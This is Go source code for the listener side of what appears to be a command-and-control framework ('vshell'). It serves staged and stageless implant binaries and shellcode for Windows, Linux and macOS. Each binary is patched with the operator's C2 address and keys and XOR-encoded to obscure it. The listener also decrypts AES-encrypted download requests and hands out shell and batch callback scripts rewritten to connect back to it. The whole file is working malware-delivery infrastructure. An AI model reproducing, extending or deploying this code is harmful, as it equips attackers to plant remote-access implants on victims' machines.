package core

// 监听器端口上的 HTTP 下载/脚本分支（官方 4.9.3 tcp/ws 监听器实测）：
//
//	GET /?a=&h=&t=&p=&encode=&stage=  下载 stage / shellcode / stageless 载荷
//	GET /?key=<hex>                   按 AES-256-CBC 加密的 JSON 配置下载载荷
//	GET /slt /slw /slk /swt /sww /swk 下发 linux.sh / windows.bat 上线脚本
//
// 这些分支在进入 core 握手/伪装前由 Peek(6) 分流；其余 HTTP 请求仍走原伪装或
// WebSocket Upgrade 逻辑，非 HTTP 数据（含直连 stage token）走 core 握手。

import (
	"bufio"
	"crypto/aes"
	"crypto/cipher"
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"strconv"
	"strings"
	"time"

	"vshell/rebuild/internal/dl"
	"vshell/rebuild/internal/logx"
	"vshell/rebuild/internal/model"
)

func isListenerQueryHead(head []byte) bool {
	return len(head) >= 6 && string(head[:6]) == "GET /?"
}

func isListenerScriptHead(head []byte) bool {
	return len(head) >= 6 && string(head[:6]) == "GET /s"
}

func listenerDownloadHeader(conn net.Conn, filename string, n int) {
	hdr := fmt.Sprintf("HTTP/1.1 200 OK\r\n"+
		"Access-Control-Allow-Origin: *\r\n"+
		"Content-Type: application/x-download;charset=utf-8\r\n"+
		"Content-Disposition:attachment; filename=%s\r\n"+
		"Content-Length: %d\r\n\r\n", filename, n)
	_, _ = conn.Write([]byte(hdr))
}

func listenerWriteDownload(conn net.Conn, filename string, body []byte) {
	listenerDownloadHeader(conn, filename, len(body))
	_, _ = conn.Write(body)
}

// handleListenerQuery 处理 GET /? 分支。
func handleListenerQuery(conn net.Conn, br *bufio.Reader, l *model.Listener) {
	_ = conn.SetReadDeadline(time.Now().Add(15 * time.Second))
	req, err := http.ReadRequest(br)
	if err != nil {
		return
	}
	_ = req.ParseForm()
	fv := func(k string) string {
		if v := req.URL.Query().Get(k); v != "" {
			return v
		}
		return req.FormValue(k)
	}
	a, h, t, p := fv("a"), fv("h"), fv("t"), fv("p")
	// 官方：t 末尾的下划线被忽略（stage/ws_* 模板硬编码 "ws_"）。
	t = strings.TrimRight(t, "_")
	key, encode, stage := fv("key"), fv("encode"), fv("stage")
	if key != "" {
		handleListenerKeyDownload(conn, l, key)
		return
	}
	if a == "" || h == "" || t == "" || p == "" {
		logx.Debugf("listener %d: %s download request form error from %s", l.Id, req.URL.Path, conn.RemoteAddr())
		return
	}
	platform := map[string]string{
		"w64": "windows_amd64.exe", "w32": "windows_i386.exe",
		"l64": "linux_amd64", "l32": "linux_i386",
		"a64": "linux_arm64", "a32": "linux_arm",
		"d64": "darwin_amd64", "m64": "darwin_arm64",
	}[a]
	if platform == "" {
		return
	}
	port, err := strconv.Atoi(p)
	if err != nil || port < 0 || port > 65535 {
		return
	}
	if len(h) > 32 {
		return
	}
	var body []byte
	if stage == "true" {
		tmpl, err := dl.Load("stage", t, platform)
		if err != nil {
			return
		}
		body = append([]byte(nil), tmpl...)
		if err := dl.PatchAddrPort(body, h+":"+strconv.Itoa(port)); err != nil {
			return
		}
	} else {
		kind := "stageless"
		if strings.HasPrefix(platform, "windows") {
			kind = "shellcode"
		}
		tmpl, err := dl.Load(kind, t, platform)
		if err != nil {
			return
		}
		body = append([]byte(nil), tmpl...)
		server := h + ":" + strconv.Itoa(port)
		if t == "ws" {
			server = "ws://" + server
		}
		cfg := dl.CoreConfig{
			Server: server, Type: t, Vkey: l.Vkey, Proxy: "",
			Salt: l.EncryptSalt, L: false, E: false, D: 30, H: 10,
		}
		if _, err := dl.PatchCore(body, cfg); err != nil {
			return
		}
		if encode != "false" {
			for i := range body {
				body[i] ^= 0x99
			}
		}
	}
	listenerWriteDownload(conn, platform, body)
}

// stageKeyConf 是 GET /?key= 分支解密出的 JSON 配置。
type stageKeyConf struct {
	Arch    string `json:"arch"`
	Tp      string `json:"tp"`
	Host    string `json:"host"`
	Port    string `json:"port"`
	Proxy   string `json:"proxy"`
	Encode  bool   `json:"encode"`
	XORByte string `json:"xor_byte"`
}

// handleListenerKeyDownload 处理 GET /?key=<hex> 分支。
func handleListenerKeyDownload(conn net.Conn, l *model.Listener, key string) {
	raw, err := hex.DecodeString(key)
	if err != nil || len(raw) == 0 || len(raw)%aes.BlockSize != 0 {
		return
	}
	sum := md5.Sum([]byte(l.Vkey))
	md5hex := hex.EncodeToString(sum[:])
	blk, err := aes.NewCipher([]byte(md5hex))
	if err != nil {
		return
	}
	pt := make([]byte, len(raw))
	cipher.NewCBCDecrypter(blk, []byte(md5hex)[:aes.BlockSize]).CryptBlocks(pt, raw)
	if len(pt) == 0 {
		return
	}
	pad := int(pt[len(pt)-1])
	if pad > len(pt) {
		return
	}
	pt = pt[:len(pt)-pad]
	var conf stageKeyConf
	if err := json.Unmarshal(pt, &conf); err != nil {
		return
	}
	platform, t := conf.Arch, conf.Tp
	kind := "stageless"
	if strings.HasPrefix(platform, "windows") {
		kind = "shellcode"
	}
	tmpl, err := dl.Load(kind, t, platform)
	if err != nil {
		return
	}
	body := append([]byte(nil), tmpl...)
	server := conf.Host + ":" + conf.Port
	if t == "ws" {
		server = "ws://" + server
	}
	cfg := dl.CoreConfig{
		Server: server, Type: t, Vkey: l.Vkey, Proxy: "",
		Salt: l.EncryptSalt, L: false, E: false, D: 30, H: 10,
	}
	if _, err := dl.PatchCore(body, cfg); err != nil {
		return
	}
	if conf.Encode {
		if conf.XORByte == "" {
			// 官方原版会在 XOR 首字节处 panic；这里只发头后断开，保持进程存活。
			listenerDownloadHeader(conn, platform, len(body))
			logx.Debugf("listener %d: key download encode=true with empty xor_byte (original panics here)", l.Id)
			return
		}
		xb := conf.XORByte[0]
		for i := range body {
			body[i] ^= xb
		}
	}
	listenerWriteDownload(conn, platform, body)
}

// handleListenerScript 处理 GET /slt /slw /slk /swt /sww /swk 脚本分支。
func handleListenerScript(conn net.Conn, br *bufio.Reader, l *model.Listener) {
	_ = conn.SetReadDeadline(time.Now().Add(15 * time.Second))
	req, err := http.ReadRequest(br)
	if err != nil {
		return
	}
	var scriptName, mode string
	switch req.RequestURI {
	case "/slt":
		scriptName, mode = "linux.sh", "tcp"
	case "/slw":
		scriptName, mode = "linux.sh", "ws"
	case "/slk":
		scriptName, mode = "linux.sh", "kcp"
	case "/swt":
		scriptName, mode = "windows.bat", "tcp"
	case "/sww":
		scriptName, mode = "windows.bat", "ws"
	case "/swk":
		scriptName, mode = "windows.bat", "kcp"
	}
	if scriptName == "" {
		return
	}
	host, port := req.Host, "80"
	if i := strings.Index(host, ":"); i >= 0 {
		host, port = host[:i], host[i+1:]
	}
	tmpl, err := dl.LoadScript(scriptName)
	if err != nil {
		return
	}
	body := string(tmpl)
	body = strings.ReplaceAll(body, "host.com:55555", host+":"+port)
	body = strings.ReplaceAll(body, "h=host.com", "h="+host)
	body = strings.ReplaceAll(body, "p=55555", "p="+port)
	body = strings.ReplaceAll(body, "t=tp", "t="+mode)
	if mode == "kcp" {
		body = strings.ReplaceAll(body, "stage=true", "stage=false&encode=false")
	}
	body = strings.ReplaceAll(body, "agent", "f5bd816f"+mode)
	listenerWriteDownload(conn, scriptName, []byte(body))
}
